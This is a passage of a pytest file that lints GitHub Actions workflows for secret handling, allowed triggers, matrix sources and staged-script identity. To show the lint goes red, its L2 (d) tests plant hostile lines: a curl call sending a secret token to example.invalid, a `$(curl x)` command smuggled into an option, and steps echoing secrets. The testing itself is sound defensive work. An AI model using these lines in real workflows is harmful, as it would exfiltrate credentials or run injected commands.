# The one difference: the lint gate's format check (tools/ci_lint.py format) covers every .py file ADDED by a change, and a copy in a new folder is
# an added file, so these two copies are `ruff format`ted with the gate's own config (line length 140); the development repository's copies were never formatted.
IDENTITY_EXEMPT = {
    "ci_step.py": "ruff format of the added copy (the development repository's file predates the format check)",
    "merge_queue.py": "ruff format of the added copy (the development repository's file predates the format check)",
}


# A staged script with NO copy in the development repository, by design: it is part of the public set only (the development repository's own workflows have no use for it). Its
# BYTE and AST identity pins are not applicable; instead the development repository must not hold a script of that name (a copy there would be a second, unpinned version).
PUBLIC_ONLY = {
    "comment_containment.py": "the comment, review and issue containment of the public repository: it reads the same private rules and opens alerts in the overlay, and has no counterpart in the development repository",
    "leak_check.py": "the leak check of the public repository's pull requests: it reads the private rules from the overlay and has no counterpart in the development repository",
}


def executable_text(wf):
    """Every string a step EXECUTES or hands to something that does: the `run:` string, every `with:` value and every `env:` value of every step. How a
    comment is told from a reference: the YAML parser has already dropped every `#` comment of the file, so a mention in a comment never reaches here; inside
    a `run:` string, a line whose first non-blank character is `#` is a shell comment and is dropped too. LIMITS: a trailing ` # ...` after a command in a
    `run:` string is kept (a name there counts, which errs towards demanding the file); a path built from pieces (`scripts/$NAME`) is not seen."""
    out = []
    for job in wf["jobs"].values():
        for step in job.get("steps", []):
            run = str(step.get("run", ""))
            out.append("\n".join(line for line in run.splitlines() if not line.lstrip().startswith("#")))
            out.extend(str(v) for v in (step.get("with") or {}).values())
            out.extend(str(v) for v in (step.get("env") or {}).values())
    return "\n".join(out)


def referenced_scripts(wf):
    return sorted(set(SCRIPT_REF.findall(executable_text(wf))))


def missing_scripts(wf, staged):
    return [f"{name} is named in executable text and is not staged" for name in referenced_scripts(wf) if name not in staged]


def staged_names():
    return {f for f in os.listdir(PUBLIC_SCRIPTS) if f.endswith(".py")}


def test_every_script_a_public_workflow_runs_is_in_the_scripts_folder():
    staged = staged_names()
    seen = set()
    for n, t in public_texts().items():
        wf = load_text(t)
        seen.update(referenced_scripts(wf))
        assert missing_scripts(wf, staged) == [], n
    assert seen == {"ci_step.py", "comment_containment.py", "leak_check.py", "merge_queue.py", "plan_bases.py"}, (
        seen
    )  # not vacuous: the merge queue names three, the leak check one, the comment containment one


def test_the_reference_test_goes_red_on_a_planted_missing_script_and_ignores_comments():
    staged = staged_names()
    _, text = mutate(
        MQ,
        "      - if: failure()\n        run: python3 driver/.github/workflows/scripts/ci_step.py report merge-queue-test\n",
        "      - run: python3 .github/workflows/scripts/not_staged.py\n",
    )
    found = missing_scripts(load_text(text), staged)
    assert found == ["not_staged.py is named in executable text and is not staged"], found
    print("RED reference:", found[0])
    # the same name in a YAML comment, and in a whole-line shell comment of a run string, is not a reference
    _, text = mutate(
        MQ,
        "      - if: failure()\n        run: python3 driver/.github/workflows/scripts/ci_step.py report merge-queue-test\n",
        "      # see .github/workflows/scripts/only_in_a_comment.py\n      - run: |\n          # .github/workflows/scripts/only_in_a_shell_comment.py\n          true\n",
    )
    assert "only_in_a_comment.py" in text and missing_scripts(load_text(text), staged) == []
    # a `with:` value and an `env:` value count
    _, text = mutate(
        MQ,
        "      - if: failure()\n        run: python3 driver/.github/workflows/scripts/ci_step.py report merge-queue-test\n",
        "      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0\n        with:\n          sparse-checkout: .github/workflows/scripts/in_with.py\n      - run: 'true'\n        env:\n          S: .github/workflows/scripts/in_env.py\n",
    )
    assert [f.split()[0] for f in missing_scripts(load_text(text), staged)] == ["in_env.py", "in_with.py"]


def test_the_staged_scripts_import_only_staged_scripts():
    staged = staged_names()
    dev_scripts = {f for f in os.listdir(DEV_SCRIPTS) if f.endswith(".py")} if DEV_SCRIPTS else set()
    for f in sorted(staged):
        for dep in re.findall(r"^\s*(?:from|import)\s+(\w+)", open(os.path.join(PUBLIC_SCRIPTS, f)).read(), re.M):
            assert not (f"{dep}.py" in dev_scripts and f"{dep}.py" not in staged), (
                f"{f} imports {dep}.py, a script that is not in the scripts folder"
            )
    assert staged == {"bases.py", "ci_step.py", "comment_containment.py", "gh_api.py", "leak_check.py", "merge_queue.py", "plan_bases.py", "uv_seed.py"}, (
        staged
    )  # uv_seed.py: merge_queue.py imports it


def identity_findings(public_dir, internal_dir, exempt, public_only=None):
    public_only = PUBLIC_ONLY if public_only is None else public_only
    out = []
    for f in sorted(x for x in os.listdir(public_dir) if x.endswith(".py")):
        if f in exempt:
            continue
        other = os.path.join(internal_dir, f)
        if f in public_only:
            if os.path.exists(other):
                out.append(f"{f}: listed in PUBLIC_ONLY, yet the development repository has a copy of it (a second, unpinned version)")
            continue
        if not os.path.exists(other):
            out.append(
                f"{f}: staged, but the development repository has no copy to be identical to (add it to IDENTITY_EXEMPT with the reason, or to PUBLIC_ONLY if it is public-only, or remove the pin)"
            )
        elif open(os.path.join(public_dir, f), "rb").read() != open(other, "rb").read():
            out.append(f"{f}: staged copy differs from the development repository's .github/workflows/scripts/{f}")
    return out


def ast_findings(public_dir, internal_dir, names):
    import ast

    return [
        f"{f}: staged copy is not AST-identical to the development repository's copy"
        for f in sorted(names)
        if ast.dump(ast.parse(open(os.path.join(public_dir, f)).read())) != ast.dump(ast.parse(open(os.path.join(internal_dir, f)).read()))
    ]


@dev_only
def test_each_staged_script_is_byte_identical_to_the_development_repositorys_copy_or_ast_identical_when_exempt():
    assert identity_findings(PUBLIC_SCRIPTS, DEV_SCRIPTS, IDENTITY_EXEMPT) == []
    assert ast_findings(PUBLIC_SCRIPTS, DEV_SCRIPTS, IDENTITY_EXEMPT) == []
    assert all(f in staged_names() for f in IDENTITY_EXEMPT)


def test_the_public_only_script_has_no_copy_in_the_development_repository_and_a_planted_copy_is_red(tmp_path):
    assert set(PUBLIC_ONLY) <= staged_names()
    pub, internal = tmp_path / "pub", tmp_path / "internal"
    pub.mkdir()
    internal.mkdir()
    (pub / "only.py").write_text("x = 1\n")
    found = identity_findings(str(pub), str(internal), {}, {})
    assert len(found) == 1 and found[0].startswith("only.py: staged, but the development repository has no copy"), found
    assert identity_findings(str(pub), str(internal), {}, {"only.py": "public only"}) == []
    (internal / "only.py").write_text("x = 1\n")
    found = identity_findings(str(pub), str(internal), {}, {"only.py": "public only"})
    assert found == ["only.py: listed in PUBLIC_ONLY, yet the development repository has a copy of it (a second, unpinned version)"], found
    print("RED public-only:", found[0])


def test_the_identity_pin_goes_red_on_a_planted_difference(tmp_path):
    pub, internal = tmp_path / "pub", tmp_path / "internal"
    pub.mkdir()
    internal.mkdir()
    (internal / "a.py").write_bytes(b"x = 1\n")
    (pub / "a.py").write_bytes(b"x = 2\n")
    found = identity_findings(str(pub), str(internal), {})
    assert found == ["a.py: staged copy differs from the development repository's .github/workflows/scripts/a.py"], found
    print("RED identity:", found[0])
    assert identity_findings(str(pub), str(internal), {"a.py": "a stated public difference"}) == []


def test_the_ast_pin_goes_red_on_a_planted_code_change_and_not_on_a_format_change(tmp_path):
    pub, internal = tmp_path / "pub", tmp_path / "internal"
    pub.mkdir()
    internal.mkdir()
    (internal / "a.py").write_text("x = [1,2]  # c\n")
    (pub / "a.py").write_text("x = [\n    1,\n    2,\n]\n")
    assert ast_findings(str(pub), str(internal), ["a.py"]) == []
    (pub / "a.py").write_text("x = [1, 3]\n")
    found = ast_findings(str(pub), str(internal), ["a.py"])
    assert found == ["a.py: staged copy is not AST-identical to the development repository's copy"], found
    print("RED ast:", found[0])


# ---------------------------------------------------------------------------------------------------------------------------------- nothing private in a public file
NEUTRAL_PATTERNS = {
    "a review-round or finding id": r"Diamond|(?i:round[ -]?[0-9])|\bF[0-9]+\b|\bw-[0-9]+\b",
    "a checklist id": r"(?i)checklist|\bg[0-9]{3}\b",
    "an internal report or tool name": r"BUILD-REPORT|p6gate",
}


def test_no_review_round_checklist_or_report_name_in_the_public_workflows_or_staged_scripts():
    """A tripwire for the words that name this deployment's review process. Scope: the public workflow files and the staged scripts (not the real-terms scan, which
    runs at publication and reads a vocabulary this file does not hold)."""
    texts = dict(public_texts())
    texts.update({f"scripts/{f}": open(os.path.join(PUBLIC_SCRIPTS, f)).read() for f in staged_names()})
    for what, pat in NEUTRAL_PATTERNS.items():
        hits = [(n, m.group()) for n, t in texts.items() for m in re.finditer(pat, t)]
        assert hits == [], (what, hits)
    assert re.search(
        NEUTRAL_PATTERNS["a review-round or finding id"], "see F10 of the Diamond of round 1"
    )  # the tripwire fires on the shape it is for


# ---- F18: matrix.* only from a literal list or a plan output
PLAN_JOB = "  plan:\n    runs-on: ubuntu-latest\n    outputs:\n      m: ${{ steps.p.outputs.m }}\n    steps:\n      - id: p\n        run: python3 .github/workflows/scripts/plan_bases.py\n"
MATRIX_HEAD = "name: p\non: pull_request_target\njobs:\n" + PLAN_JOB + "  j:\n    needs: plan\n    runs-on: ubuntu-latest\n"


@pytest.mark.parametrize(
    "matrix",
    [
        '    strategy:\n      matrix:\n        base: ["${{ github.head_ref }}"]\n',
        "    strategy:\n      matrix: ${{ fromJSON(github.event.pull_request.body) }}\n",
        "    strategy:\n      matrix: ${{ fromJSON(inputs.cells) }}\n",
        "",
    ],
    ids=["literal-with-head_ref", "fromJSON-of-the-event-body", "fromJSON-of-an-input", "no-matrix"],
)
def test_l4_red_on_matrix_values_that_are_not_from_a_plan_output_or_a_literal(matrix):
    found = l4_findings("planted.yml", MATRIX_HEAD + matrix + "    steps:\n      - run: echo ${{ matrix.base }}\n", allow_list=True)
    assert found and "matrix.* only from a literal matrix or fromJSON" in found[0], found
    print("RED L4 (matrix):", found[0])


@pytest.mark.parametrize(
    "plan_job",
    [
        PLAN_JOB.replace(
            "${{ steps.p.outputs.m }}", '{"base":["${{ github.head_ref }}"]}'
        ),  # the reviewer's plant: head_ref in the provider's own outputs
        PLAN_JOB.replace("${{ steps.p.outputs.m }}", "${{ format('{0}', github.event.pull_request.title) }}"),
        PLAN_JOB.replace("${{ steps.p.outputs.m }}", "${{ steps.other.outputs.m }}"),  # a step that does not exist in the provider
        PLAN_JOB.replace(
            "python3 .github/workflows/scripts/plan_bases.py", "echo m=$TITLE >> $GITHUB_OUTPUT"
        ),  # the step is not one of our named scripts
    ],
    ids=["head_ref-in-outputs", "event-field-in-outputs", "output-of-a-step-that-is-not-its-own", "step-runs-no-named-script"],
)
def test_l4_red_when_the_matrix_provider_exports_anything_but_a_named_script_step_output(plan_job):
    plant = (
        "name: p\non: pull_request_target\njobs:\n"
        + plan_job
        + "  j:\n    needs: plan\n    runs-on: ubuntu-latest\n    strategy:\n      matrix: ${{ fromJSON(needs.plan.outputs.m) }}\n    steps:\n      - run: echo ${{ matrix.base }}\n"
    )
    found = l4_findings("planted.yml", plant, allow_list=True)
    assert found and "matrix.* only from" in found[0], found
    print("RED L4 (matrix provider):", found[0])


def test_l4_red_on_a_matrix_from_the_output_of_a_job_that_runs_pr_code_and_green_from_a_plan_job():
    head = "name: p\non: pull_request\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0\n"
    tail = "  j:\n    needs: build\n    runs-on: ubuntu-latest\n    strategy:\n      matrix: ${{ fromJSON(needs.build.outputs.m) }}\n    steps:\n      - run: echo ${{ matrix.base }}\n"
    found = l4_findings("planted.yml", head + tail, allow_list=True)
    assert found and "matrix.*" in found[0], found
    ok = (
        MATRIX_HEAD
        + "    strategy:\n      matrix: ${{ fromJSON(needs.plan.outputs.m) }}\n    steps:\n      - run: echo ${{ matrix.base }}\n"
    )
    assert l4_findings("ok.yml", ok, allow_list=True) == []


# ---- F16: the fork label event, and the plan's fork drop
def test_the_test_job_has_no_job_level_condition_on_the_event_pr_and_a_fork_label_event_still_tests_the_in_repo_candidates(
    tmp_path, monkeypatch, capsys
):
    """The delta review's probe, made a test. A `queue` label on a fork-head PR (#5) while in-repo #1 is queued: the plan lists #5 in `forks` and plans #1. If the test job's own
    `if` depended on the event's PR it would skip the WHOLE matrix and #1 would go untested (the merge job then went red). So the YAML must carry no such condition (checked
    here), and with the cell running, #1 merges and #5 is dequeued (the merge job, simulated here)."""
    import importlib
    import json as _json

    FakeGH = importlib.import_module(
        "tests.queue_fakes"
    ).FakeGH  # (the fake GitHub ships with the queue tests; its module puts the scripts folder on sys.path)
    mq = importlib.import_module("merge_queue")

    wf = load_text(public_texts()[MQ])
    assert "head" not in str(wf["jobs"]["test"].get("if", "")) and "github.event.pull_request" not in str(wf["jobs"]["test"].get("if", ""))
    gh = FakeGH()
    gh.base = "b" * 40
    for n in (1, 5):
        gh.add(n)
        gh.force_push(n, str(n) * 40)
    gh.prs[5]["head_repo"] = "stranger/fork"
    h1 = "1" * 40
    gh.jobs.append({"name": mq.test_job_name(1, h1), "status": "completed", "conclusion": "success"})
    (tmp_path / "v" / "mq-verdict-1").mkdir(parents=True)
    (tmp_path / "v" / "mq-verdict-1" / "verdict.json").write_text(
        _json.dumps(
            {
                "base": "main",
                "tests": [
                    {
                        "pr": 1,
                        "head": h1,
                        "base_sha": "b" * 40,
                        "merge_sha": "m" * 40,
                        "tree_sha": "t" * 40,
                        "result": "green",
                        "failures": [],
                    }
                ],
            }
        )
    )
    monkeypatch.setenv("GITHUB_RUN_ID", "77")
    monkeypatch.setenv("GITHUB_RUN_ATTEMPT", "1")
    monkeypatch.delenv("MQ_HOP", raising=False)
    monkeypatch.setattr(mq, "Api", lambda repo: gh)
    mq.main(
        [
            "merge",
            "--repo",
            "o/r",
            "--verdict-dir",
            str(tmp_path / "v"),
            "--candidates",
            _json.dumps({"main": [{"n": 1, "head": h1}]}),
            "--forks",
            "[5]",
        ]
    )
    assert gh.merged == [1] and "queue" not in gh.prs[5]["labels"]


def test_the_plan_drops_fork_heads_in_the_staged_scripts():
    plan_src = open(os.path.join(PUBLIC_SCRIPTS, "plan_bases.py")).read()
    merge_src = open(os.path.join(PUBLIC_SCRIPTS, "merge_queue.py")).read()
    assert fork_drop_findings(plan_src, merge_src) == []
    # planted: queued_prs no longer filters fork heads; plan_forks no longer lists them
    assert fork_drop_findings(plan_src, merge_src.replace("or is_fork_head(api, p)", "")) == [
        "queued_prs does not call is_fork_head (a fork head would be planned and tested)"
    ]
    assert fork_drop_findings(plan_src.replace("queued_forks(api, b)", "[]"), merge_src) == [
        "plan_bases.plan_forks does not call queued_forks (the dropped fork heads would not be listed for the merge job)"
    ]


# ---- F21: an API error is retried once and is not reported as a fork
def run_recheck_sequence(tmp_path, answers, repo="o/r", pr="7"):
    """The first step with a fake `gh` that answers from a sequence (one answer per call, the last repeats); MQ_RETRY_SLEEP=0."""
    bindir = tmp_path / "bin"
    bindir.mkdir(exist_ok=True)
    state = tmp_path / "calls"
    state.write_text("0")
    gh = bindir / "gh"
    gh.write_text(
        '#!/bin/bash\nn=$(cat "$STATE"); echo $((n+1)) > "$STATE"\nIFS=, read -ra A <<< "$ANSWERS"\ni=$n; [ "$i" -ge "${#A[@]}" ] && i=$((${#A[@]}-1))\n'
        'a="${A[$i]}"\nif [ "$a" = FAIL ]; then echo "HTTP 502" >&2; exit 1; fi\nif [ "$a" = NULL ]; then echo ""; exit 0; fi\necho "$a"\n'
    )
    gh.chmod(0o755)
    env = {
        "PATH": f"{bindir}:/usr/bin:/bin",
        "MQ_REPO": repo,
        "MQ_PR": pr,
        "GH_TOKEN": "x",
        "STATE": str(state),
        "ANSWERS": ",".join(answers),
        "MQ_RETRY_SLEEP": "0",
    }
    p = subprocess.run(["bash", "-e", "-c", recheck_script()], env=env, capture_output=True, text=True, timeout=60)
    return p, int(state.read_text())


def test_a_transient_api_error_is_retried_once_and_a_persistent_one_is_not_called_a_fork(tmp_path):
    p, calls = run_recheck_sequence(tmp_path, ["FAIL", "o/r"])
    assert p.returncode == 0 and calls == 2, (p.stdout, p.stderr)  # the first call fails, the retry reads the real head repository
    (tmp_path / "b").mkdir()
    p, calls = run_recheck_sequence(tmp_path / "b", ["FAIL"])
    assert (
        p.returncode == 1
        and calls == 2
        and "could not read the head repository of PR 7 (API error, retried once: HTTP 502)" in p.stdout
        and "refused" not in p.stdout
    ), (p.stdout, calls)
    (tmp_path / "c").mkdir()
    p, calls = run_recheck_sequence(tmp_path / "c", ["stranger/fork"])
    assert (
        p.returncode == 1 and calls == 1 and "has its head in 'stranger/fork'" in p.stdout
    )  # a real mismatch is refused at once, not retried


# ---- F24: the mode switch
def test_the_public_set_is_where_the_mode_says_it_is():
    if DEV_REPO:
        # the map's source folder, read from the release tool's text (not imported: the tool does not ship, and a shipped test must import only shipped modules)
        release_tool = os.path.join(ROOT, "tools", "release_prep.py")
        assert os.path.exists(release_tool), (
            "a tree that has publish/github/workflows/ but no tools/release_prep.py is neither the development repository nor the published tree"
        )
        source = open(release_tool).read()
        found_map = re.search(r'^MAP_SOURCE\s*=\s*"([^"]+)"', source, re.M)
        assert found_map, "tools/release_prep.py has no MAP_SOURCE constant: the mode switch cannot be checked against the map"
        map_source = found_map.group(1)
        assert map_source == "publish/github/workflows/" and SOURCE_DIR == os.path.join(ROOT, map_source.rstrip("/")), (
            map_source,
            SOURCE_DIR,
        )
    else:
        assert not os.path.exists(SOURCE_DIR)  # the published tree has the public set in .github/workflows and no publish/ copy of it
        assert PUBLIC_DIR == DOT_DIR


# ---- F27: the trigger allow-list
REVIEWERS_MERGE_GROUP_PLANT = """name: p
on: merge_group
permissions: {}
jobs:
  j:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0
      - run: make test
        env:
          DEPLOY: ${{ secrets.DEPLOY_KEY }}
"""


def test_the_reviewers_merge_group_plant_is_red_by_the_trigger_allow_list():
    """The delta review's plant: `merge_group`, a job holding a secret, a ref-less checkout (the merge-group commit holds PR code), then `make test`. The other lints do not
    reason about this trigger's default checkout; the allow-list refuses the trigger outright."""
    wf = load_text(REVIEWERS_MERGE_GROUP_PLANT)
    found = trigger_findings("planted.yml", wf)
    assert found and found[0].startswith(
        "L0 planted.yml: trigger 'merge_group' is not allowed (its default checkout is the merge-group commit"
    ), found
    print("RED L0:", found[0])


@pytest.mark.parametrize("trigger", sorted(REFUSED_TRIGGERS))
def test_each_refused_trigger_is_red_with_its_reason(trigger):
    wf = load_text(
        f"name: p\non:\n  {trigger}:\njobs:\n  j:\n    runs-on: ubuntu-latest\n    permissions:\n      contents: read\n    steps:\n      - run: echo hi\n"
    )
    found = trigger_findings("planted.yml", wf)
    assert found == [f"L0 planted.yml: trigger {trigger!r} is not allowed ({REFUSED_TRIGGERS[trigger]})"], found
    print("RED L0:", found[0])


@pytest.mark.parametrize("form", ["on: fork", "on: [push, fork]", "on:\n  push:\n  fork:"])
def test_any_trigger_outside_the_allow_list_is_red_in_every_yaml_form(form):
    wf = load_text(f"name: p\n{form}\njobs:\n  j:\n    runs-on: ubuntu-latest\n    permissions: {{}}\n    steps:\n      - run: echo hi\n")
    assert trigger_findings("planted.yml", wf) == ["L0 planted.yml: trigger 'fork' is not allowed (not in the allow-list)"]


def test_the_allowed_triggers_pass_and_the_real_files_use_only_them():
    for e in ALLOWED_TRIGGERS:
        wf = load_text(
            f"name: p\non:\n  {e}:\njobs:\n  j:\n    runs-on: ubuntu-latest\n    permissions: {{}}\n    steps:\n      - run: echo hi\n"
        )
        assert trigger_findings("ok.yml", wf) == [], e
    for n, x in public_texts().items():
        used = events(load_text(x))
        assert used <= set(ALLOWED_TRIGGERS) | set(L0_EXCEPTIONS.get(n, {})), (n, used)
    # a refused trigger is used by the one file that is named for it, and by no other
    assert {n for n, x in public_texts().items() if events(load_text(x)) & set(REFUSED_TRIGGERS)} == {n for n in L0_EXCEPTIONS if n in public_texts()}


# ---------------------------------------------------------------------------------------------------------------------------------- L2 (d): the overlay secret and its one holder
def holders_of(secret):
    return [(n, j) for n, t in public_texts().items() for j, job in load_text(t)["jobs"].items() if mentions_secret(job, secret)]


def test_each_secret_is_named_by_its_listed_jobs_and_no_other_job_of_the_public_set_and_each_exception_has_its_reason():
    """Not vacuous: the rule has real holders to judge, the table's reason is stated, and the table, the shapes and the files agree."""
    assert holders_of(OVERLAY_SECRET) == [(CC, "detect"), (LC, "leak-check"), SHARED_HOLDER]  # the calling file names the secret too, by name, in its one calling job
    assert holders_of(MINIMISE_SECRET) == [(CC, "minimise")] and holders_of(ALERT_SECRET) == [(CC, "alert")]
    # the tables and the files agree: every entry is a job of a file of the set (the shared file included) and every holder of a secret has an entry
    assert sorted(L2_SECRET_EXCEPTIONS) == sorted(HOLDER_SHAPE)
    # every holder of a secret has an entry, except the calling job (judged by caller_findings, listed in CALLER_SECRET_EXCEPTION_NAMES); the one entry with no public file is the fixture's
    assert sorted(h for h in HOLDER_SHAPE if h[0] in public_texts()) == sorted({h for s in SECRETS for h in holders_of(s)} - CALLER_SECRET_EXCEPTION_NAMES)
    assert not CALLER_SECRET_EXCEPTION_NAMES & set(HOLDER_SHAPE)
    assert [h for h in HOLDER_SHAPE if h[0] not in public_texts()] == [(HOLD, "leak-check")]
    assert all(isinstance(v, str) and len(v) > 40 for v in L2_SECRET_EXCEPTIONS.values())
    assert {HOLDER_SHAPE[h]["secret"] for h in HOLDER_SHAPE} == set(SECRETS)
    for (n, j), spec in HOLDER_SHAPE.items():
        if n not in public_texts():
            continue
        wf = load_text(public_texts()[n])
        assert holds_secret_or_write(wf, wf["jobs"][j]) and not runs_pr_code(wf, wf["jobs"][j]), (n, j)
        assert l2_secret_findings(n, wf) == [] and l2_findings(n, wf) == [], (n, j)
        assert spec["triggers"] == events(wf) and wf["jobs"][j]["environment"] == spec["environment"]


def test_the_leak_check_workflow_calls_the_shared_file_on_the_four_events_and_reads_nothing_itself():
    lc = load_text(public_texts()[LC])
    on = lc.get("on", lc.get(True))
    assert on == {"pull_request_target": {"types": ["opened", "synchronize", "reopened", "edited"]}}, on
    job = lc["jobs"]["leak-check"]
    assert "runs-on" not in job and "environment" not in job and "steps" not in job, "the calling job runs nothing: the runner and the environment are the shared file's"
    assert job["permissions"] == {"contents": "read", "pull-requests": "read"}
    assert job["uses"].startswith(CALLER_TARGET + "@") and set(job) == {"uses", "permissions", "secrets"}
    # the holder fixture keeps the old assertions over the old shape: the literal runner, the environment, two steps and no PR text in the run line
    hold = load_text(lint_texts()[HOLD])["jobs"]["leak-check"]
    assert hold["runs-on"] == LITERAL and hold["environment"] == "leak-check" and hold["permissions"] == {"contents": "read", "pull-requests": "read"}
    assert [s.get("uses", "").split("@")[0] or s["run"] for s in hold["steps"]] == [
        "actions/checkout",
        "python3 .github/workflows/scripts/leak_check.py --max-terms-age-hours 192",
    ]
    assert "ref" not in (hold["steps"][0].get("with") or {}) and "repository" not in (hold["steps"][0].get("with") or {})
    assert "github.event" not in hold["steps"][1]["run"]


def planted_lc(old, new):
    wf, text = mutate(HOLD, old, new)
    return wf


@pytest.mark.parametrize(
    ("what", "old", "new", "expect"),
    [
        (
            "a second trigger",
            "on:\n  pull_request_target:",
            "on:\n  pull_request:\n    types: [opened]\n  pull_request_target:",
            "has triggers",
        ),
        (
            "a self-hosted runner",
            "runs-on: ubuntu-latest   # literal, always",
            "runs-on: ${{ vars.CI_RUNNER || 'ubuntu-latest' }}",
            "must be the literal",
        ),
        ("no environment", "    environment: leak-check", "    # no environment", "names no `environment:`"),
        ("a write permission", "      pull-requests: read", "      pull-requests: write", "read values only"),
        (
            "a checkout of the head",
            "        with:\n          persist-credentials: false",
            "        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n          persist-credentials: false",
            "checks out",
        ),
        (
            "a checkout of another repository",
            "        with:\n          persist-credentials: false",
            "        with:\n          repository: someone/else\n          persist-credentials: false",
            "checks out",
        ),
        (
            "persisted credentials",
            "          persist-credentials: false",
            "          persist-credentials: true",
            "persist-credentials: false",
        ),
        (
            "a job-level env holding the secret",
            "    timeout-minutes: 15",
            "    timeout-minutes: 15\n    env:\n      T: ${{ secrets.OVERLAY_READ_TOKEN }}",
            "job-level `env:`",
        ),
        (
            "the secret in the run text",
            "        run: python3 .github/workflows/scripts/leak_check.py",
            "        run: python3 .github/workflows/scripts/leak_check.py ${{ secrets.OVERLAY_READ_TOKEN }}",
            "outside its `env:`",
        ),
        (
            "the secret passed to a second command",
            "        run: python3 .github/workflows/scripts/leak_check.py",
            '        run: curl -H "$OVERLAY_READ_TOKEN" https://example.invalid/',
            "other than one staged script",
        ),
        (
            "a third-party action beside the secret",
            "      - name: check the pull request's",
            "      - uses: someone/some-action@v1\n      - name: check the pull request's",
            "only actions/checkout",
        ),
        (
            "an added pip install step",
            "      - name: check the pull request's",
            "      - run: pip install requests\n      - name: check the pull request's",
            "exactly two steps",
        ),
        (
            "an added step after the secret step",
            "        run: python3 .github/workflows/scripts/leak_check.py --max-terms-age-hours 192\n",
            "        run: python3 .github/workflows/scripts/leak_check.py --max-terms-age-hours 192\n      - run: echo done\n",
            "exactly two steps",
        ),
        (
            "the secret step running another staged script",
            "        run: python3 .github/workflows/scripts/leak_check.py --max-terms-age-hours 192",
            "        run: python3 .github/workflows/scripts/merge_queue.py",
            "exactly two steps",
        ),
        (
            "a non-numeric option on the secret step",
            "leak_check.py --max-terms-age-hours 192",
            "leak_check.py --max-terms-age-hours $(curl x)",
            "exactly two steps",
        ),
        (
            "the secret at workflow level",
            "permissions: {}\n\nconcurrency:",
            "permissions: {}\nenv:\n  T: ${{ secrets.OVERLAY_READ_TOKEN }}\n\nconcurrency:",
            "workflow-level key",
        ),
    ],
)
def test_l2_d_red_on_each_planted_deviation_of_the_overlay_secrets_holder(what, old, new, expect):
    wf = planted_lc(old, new)
    found = l2_secret_findings(HOLD, wf) + l2_findings(HOLD, wf)
    assert any(expect in f for f in found), (what, found)
    print("RED L2 (d):", what, "->", [f for f in found if expect in f][0])


@pytest.mark.parametrize(
    "ref",
    [
        "      - run: echo ${{ secrets.OVERLAY_READ_TOKEN }}",
        "      - run: echo ${{ secrets.overlay_read_token }}",
        "      - run: echo ${{ secrets['OVERLAY_READ_TOKEN'] }}",
        "      - run: echo ${{ toJSON(secrets) }}",
    ],
)
def test_l2_d_red_on_any_other_job_that_reads_the_overlay_secret_by_any_spelling(ref):
    other = "  other:\n    runs-on: ubuntu-latest\n    permissions:\n      contents: read\n    steps:\n" + ref + "\n"
    text = lint_texts()[HOLD] + other
    found = l2_secret_findings(HOLD, load_text(text))
    assert any("job 'other'" in f for f in found), (ref, found)
    # the calling job's file takes the same extra job: red there too
    found = l2_secret_findings(LC, load_text(public_texts()[LC] + other))
    assert any("job 'other'" in f for f in found), (ref, found)
    print("RED L2 (d), another job:", ref.strip(), "->", found[0])
    # the same job in the other workflows of the set is also red (the secret is named by workflow file and job)
    found = l2_secret_findings(CI, load_text(public_texts()[CI] + other))
    assert any("job 'other'" in f for f in found), found


def test_l2_d_does_not_flag_the_other_workflows_secrets_and_flags_a_renamed_holder_job():
    for n in (CI, MQ):
        assert l2_secret_findings(n, load_text(public_texts()[n])) == []
    wf = load_text(lint_texts()[HOLD].replace("  leak-check:\n    name: leak-check", "  renamed:\n    name: leak-check"))
    found = l2_secret_findings(HOLD, wf)
    assert any("job 'renamed' references the secret OVERLAY_READ_TOKEN and is not its named holder" in f for f in found), found
    print("RED L2 (d), a holder not in the table:", found[0])


# ---------------------------------------------------------------------------------------------------------------------------------- the comment-containment workflow: L0 exceptions and L2 (d) holders
def cc_text():
    return public_texts()[CC]


def cc_planted(old, new, job=None, count=1):
    """The comment workflow's text with `old` replaced by `new`, inside the section of `job` only when given (the three jobs share lines)."""
    text = cc_text()
    if job is None:
        assert old in text, old
        return load_text(text.replace(old, new, count))
    start = text.index(f"\n  {job}:\n")
    nxt = [text.index(f"\n  {o}:\n") for o in ("detect", "minimise", "alert") if o != job and text.index(f"\n  {o}:\n") > start]
    end = min(nxt) if nxt else len(text)
    section = text[start:end]
    assert old in section, (job, old)
    return load_text(text[:start] + section.replace(old, new, count) + text[end:])


def test_l0_names_the_comment_workflow_for_its_two_event_triggers_with_a_reason_each_pins_its_schedule_and_only_that_file():
    wf = load_text(cc_text())
    assert trigger_findings(CC, wf) == [] and events(wf) == set(L0_EXCEPTIONS[CC]) | {"schedule"}
    assert set(L0_EXCEPTIONS[CC]) == {"issue_comment", "issues"} <= set(REFUSED_TRIGGERS)
    assert all(len(e["reason"]) > 40 and e["types"] for e in L0_EXCEPTIONS[CC].values())
    assert list(L0_EXCEPTIONS) == [CC, SHARED] and list(L0_SCHEDULE) == [CC]
    # the same file text under any other name is red, trigger by trigger, with the refused trigger's own reason
    found = trigger_findings("other.yml", wf)
    assert sorted(found) == sorted(f"L0 other.yml: trigger {e!r} is not allowed ({REFUSED_TRIGGERS[e]})" for e in L0_EXCEPTIONS[CC]), found
    print("RED L0, the comment workflow under another file name:", found[0])
    # and another real workflow that adds one of the two is red
    for rel, trig in ((LC, "issue_comment"), (CI, "issues"), (MQ, "issues"), (LC, "issue_comment")):
        text = public_texts()[rel]
        text = re.sub(r"^on:\n", f"on:\n  {trig}:\n    types: [created, edited]\n", text, count=1, flags=re.M)
        found = trigger_findings(rel, load_text(text))
        assert found == [f"L0 {rel}: trigger {trig!r} is not allowed ({REFUSED_TRIGGERS[trig]})"], (rel, trig, found)


@pytest.mark.parametrize("review_event", ["pull_request_review", "pull_request_review_comment"])
def test_l0_refuses_the_review_events_in_the_comment_workflow_as_everywhere_else(review_event):
    wf = cc_planted("on:\n  issue_comment:", f"on:\n  {review_event}:\n    types: [submitted]\n  issue_comment:")
    found = trigger_findings(CC, wf)
    assert any(f"trigger {review_event!r} is not allowed" in f for f in found), found
    print("RED L0, a review event in the comment workflow:", found[0])


@pytest.mark.parametrize(
    ("old", "new"),
    [
        ('    - cron: "*/10 * * * *"', '    - cron: "* * * * *"'),
